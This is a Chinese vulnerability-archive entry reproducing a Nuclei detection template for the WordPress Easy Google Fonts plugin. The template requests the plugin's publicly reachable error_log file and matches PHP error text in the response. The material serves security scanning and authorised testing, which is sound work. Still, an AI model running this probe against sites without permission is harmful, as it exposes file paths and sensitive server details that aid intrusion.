---
title: 'wp-easy-google-fonts-log-disclosure: WordPress Easy Google Fonts - Error Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Easy Google Fonts
published: '2025-12-12'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-easy-google-fonts-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/L7tH79NjMBJQ_cQbKLM_ZZp1VXd_S21ThwBGKMStuM2Uo8MfyfqnhmrxkglxgzwGRpCnOzU-j799BnNhZYYgMiN311hDzmIwf-_qLCMobPJgdiQ6B7Q5vEaLjyVwf2XOm3A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-easy-google-fonts-log-disclosure.yaml
- https://s4e.io/tools/wordpress-easy-google-fonts-error-log-disclosure-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-easy-google-fonts-error-log-disclosure_28309
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-easy-google-fonts-log-disclosure: WordPress Easy Google Fonts - Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/L7tH79NjMBJQ_cQbKLM_ZZp1VXd_S21ThwBGKMStuM2Uo8MfyfqnhmrxkglxgzwGRpCnOzU-j799BnNhZYYgMiN311hDzmIwf-_qLCMobPJgdiQ6B7Q5vEaLjyVwf2XOm3A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Easy Google Fonts
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

Detected WordPress Easy Google Fonts plugin debug log file, potentially revealing file paths, errors, and sensitive information.

## PoC

```yaml
id: wp-easy-google-fonts-log-disclosure

info:
  name: WordPress Easy Google Fonts - Error Log Disclosure
  author: 0x_Akoko
  severity: low
  description: |
    Detected WordPress Easy Google Fonts plugin debug log file, potentially revealing file paths, errors, and sensitive information.
  reference:
    - https://wordpress.org/plugins/easy-google-fonts/
  metadata:
    verified: true
    max-request: 1
  tags: wordpress,wp-plugin,exposure,easy-google-fonts,logs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/easy-google-fonts/error_log"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'regex("\\[\\d{2}-[A-Za-z]{3}-\\d{4} \\d{2}:\\d{2}:\\d{2}", body)'
          - 'contains_any(body, "PHP Fatal error:", "PHP Warning:", "PHP Notice:", "PHP Parse error:")'
        condition: and
# digest: 4b0a00483046022100ba763a3adda588c30d50654c739a947d8331ae981113d9b081727281710623ad022100e9f3a5b241fbb6a4a3b6f7f5cb02d8c3f3426ad26550e00726fcd41b767fc4b9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-easy-google-fonts-log-disclosure-wordpress-easy-google-fonts-error-log-disclosure.yaml`](../../pocs/2025/2025_wp-easy-google-fonts-log-disclosure-wordpress-easy-google-fonts-error-log-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-easy-google-fonts-log-disclosure.yaml
- https://s4e.io/tools/wordpress-easy-google-fonts-error-log-disclosure-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-easy-google-fonts-error-log-disclosure_28309
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
